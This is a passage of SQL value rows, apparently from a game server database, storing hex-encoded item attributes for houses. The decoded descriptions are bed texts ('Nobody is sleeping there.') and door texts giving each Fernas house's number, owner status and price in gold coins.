(26, 0, 0x9803db030701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(26, 0, 0x9903db030701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(26, 0, 0xa103df030601000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(26, 0, 0xa203df030601000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(26, 0, 0xa203de030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233236272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313032303030303020676f6c6420636f696e732e00, ''),
(26, 0, 0x9c03e0030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233236272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313032303030303020676f6c6420636f696e732e00, ''),
(26, 0, 0x9d03e0030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233236272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313032303030303020676f6c6420636f696e732e00, ''),
(26, 0, 0xa103e2030601000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(26, 0, 0xa203e2030601000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(27, 0, 0xa903e2030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(27, 0, 0xa903e3030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(27, 0, 0xa403e6030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233237272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(27, 0, 0xa903e6030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(27, 0, 0xa903e7030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(27, 0, 0xa703e8030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233237272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(28, 0, 0xbd03e00306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(28, 0, 0xbd03e10306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(28, 0, 0xc103e0030601000000894d00, ''),
(28, 0, 0xc303e0030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233238272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(29, 0, 0xbd03e50306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(29, 0, 0xbd03e60306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(29, 0, 0xc103e4030601000000894d00, ''),
(29, 0, 0xc303e5030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233239272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(30, 0, 0xbd03ec0306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(30, 0, 0xbd03ed0306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(30, 0, 0xc103ec030601000000894d00, ''),
(30, 0, 0xc303ec030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233330272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(31, 0, 0xc503f5030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(31, 0, 0xc503f6030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(31, 0, 0xc603f4030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233331272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203532303030303020676f6c6420636f696e732e00, ''),
(32, 0, 0xbb03f4030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233332272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203530303030303020676f6c6420636f696e732e00, ''),
(32, 0, 0xbc03f5030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(32, 0, 0xbc03f6030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(33, 0, 0xb103e1030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(33, 0, 0xb103e2030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(33, 0, 0xb503e0030601000000894d00, ''),
(33, 0, 0xb803e0030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233333272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203633303030303020676f6c6420636f696e732e00, ''),
(34, 0, 0xb503e7030601000000894d00, ''),
(34, 0, 0xb003e8030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(34, 0, 0xb003e9030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(34, 0, 0xb803e8030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233334272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203633303030303020676f6c6420636f696e732e00, ''),
(35, 0, 0xb003ed030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(35, 0, 0xb003ee030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(35, 0, 0xb503ed030601000000894d00, ''),
(35, 0, 0xb803ed030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233335272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203538303030303020676f6c6420636f696e732e00, ''),
(36, 0, 0xb803fd0307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(36, 0, 0xb803fe0307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(36, 0, 0xc103fc030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233336272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313432303030303020676f6c6420636f696e732e00, ''),
(37, 0, 0xd50303040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(37, 0, 0xd50304040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(37, 0, 0xd50305040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(37, 0, 0xd50306040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(37, 0, 0xd80307040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233337272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203532303030303020676f6c6420636f696e732e00, ''),
(38, 0, 0xe30303040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(38, 0, 0xe30304040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(38, 0, 0xe30305040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(38, 0, 0xe30306040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(38, 0, 0xe20307040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233338272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203533303030303020676f6c6420636f696e732e00, ''),
(39, 0, 0xeb0305040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233339272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313037303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe3030e040701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xde0313040501000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0311040601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0312040601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0313040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xdf0311040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xdf0313040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0314040501000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0314040601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xde0315040601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe20312040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe20311040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe50312040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe50311040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe70310040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80313040501000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80311040601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80312040601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80310040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe00314040501000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe10316040501000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe10317040501000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe20314040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe20315040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe40315040501000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe60314040501000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe60317040501000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe70317040501000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe50315040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe50316040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233430272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313237303030303020676f6c6420636f696e732e00, ''),
(40, 0, 0xe70314040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80314040501000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80314040601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80315040601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(40, 0, 0xe80314040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(41, 0, 0xf6030a040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(41, 0, 0xf6030b040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(41, 0, 0xfa030d040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233431272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203435303030303020676f6c6420636f696e732e00, ''),
(41, 0, 0xfc0314040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233431272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203435303030303020676f6c6420636f696e732e00, ''),
(42, 0, 0xf0030e040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(42, 0, 0xf0030f040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(42, 0, 0xf40313040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233432272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203430303030303020676f6c6420636f696e732e00, ''),
(42, 0, 0xf20314040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233432272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203430303030303020676f6c6420636f696e732e00, ''),
(43, 0, 0x0704fb030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(43, 0, 0x0b04f8030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233433272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203236303030303020676f6c6420636f696e732e00, ''),
(43, 0, 0x0704fc030701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(44, 0, 0x0804fb030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233434272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203430303030303020676f6c6420636f696e732e00, ''),
(44, 0, 0x0a04f9030601000000891e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(44, 0, 0x0b04f90306010000008a1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(45, 0, 0x1304fc030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233435272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203334303030303020676f6c6420636f696e732e00, ''),
(45, 0, 0x0e0401040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(45, 0, 0x0f0401040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(46, 0, 0x1a04fc030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233436272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(46, 0, 0x160400040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(46, 0, 0x160401040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(47, 0, 0x1e04fb030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233437272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203534303030303020676f6c6420636f696e732e00, ''),
(48, 0, 0x1504db030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233438272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203533303030303020676f6c6420636f696e732e00, ''),
(48, 0, 0x1f04d9030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(48, 0, 0x1f04da030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(48, 0, 0x1a04dc030701000000894d00, ''),
(49, 0, 0xfc03c9030701000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(49, 0, 0xfd03c9030701000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(49, 0, 0xfe03cc030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233439272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203530303030303020676f6c6420636f696e732e00, ''),
(49, 0, 0xfe03d4030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233439272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203530303030303020676f6c6420636f696e732e00, ''),
(50, 0, 0x0104cd030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(50, 0, 0x0104ce030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(50, 0, 0x0704d1030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233530272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203736303030303020676f6c6420636f696e732e00, ''),
(50, 0, 0x0f04d2030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233530272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203736303030303020676f6c6420636f696e732e00, ''),
(51, 0, 0xfa03cd030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(51, 0, 0xfa03ce030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(51, 0, 0xfc03d3030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233531272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(52, 0, 0x1604cd030701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(52, 0, 0x1704cd030701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(52, 0, 0x1804ce030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233532272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(52, 0, 0x1504d1030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233532272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x2b04c5030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x2c04c5030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x2404c9030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x2c04cd030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x2c04cd030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x3104c9030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x3104ca030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233533272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320343032303030303020676f6c6420636f696e732e00, ''),
(53, 0, 0x3504c8030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(53, 0, 0x3504c9030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(53, 0, 0x3504c8030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(53, 0, 0x3504c9030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(54, 0, 0x1904b3030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(54, 0, 0x1904b4030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(54, 0, 0x1c04b7030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233534272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313339303030303020676f6c6420636f696e732e00, ''),
(54, 0, 0x1304bb030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233534272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313339303030303020676f6c6420636f696e732e00, ''),
(54, 0, 0x1804ba030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233534272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313339303030303020676f6c6420636f696e732e00, ''),
(54, 0, 0x1804bf030701000000894d00, ''),
(54, 0, 0x1b04c2030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233534272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313339303030303020676f6c6420636f696e732e00, ''),
(54, 0, 0x1604c4030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(54, 0, 0x1604c5030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(55, 0, 0x0904c2030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(55, 0, 0x0904c3030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(55, 0, 0x0f04c4030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233535272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(56, 0, 0x0904c9030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(56, 0, 0x0904ca030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(56, 0, 0x0f04cb030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233536272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(57, 0, 0xfa03bf030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(57, 0, 0xfa03c0030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(57, 0, 0xff03c1030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233537272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203139303030303020676f6c6420636f696e732e00, ''),
(58, 0, 0xfa03c4030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(58, 0, 0xfa03c5030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(58, 0, 0xff03c6030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233538272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203139303030303020676f6c6420636f696e732e00, ''),
(59, 0, 0x0904b1030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233539272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203630303030303020676f6c6420636f696e732e00, ''),
(59, 0, 0x0604b4030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233539272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203630303030303020676f6c6420636f696e732e00, ''),
(59, 0, 0x0c04b4030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233539272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203630303030303020676f6c6420636f696e732e00, ''),
(59, 0, 0x0504b9030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(59, 0, 0x0504ba030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(60, 0, 0x0504a8030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233630272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203431303030303020676f6c6420636f696e732e00, ''),
(60, 0, 0x0804aa030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233630272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203431303030303020676f6c6420636f696e732e00, ''),
(61, 0, 0x1404a4030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(61, 0, 0x1404a5030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
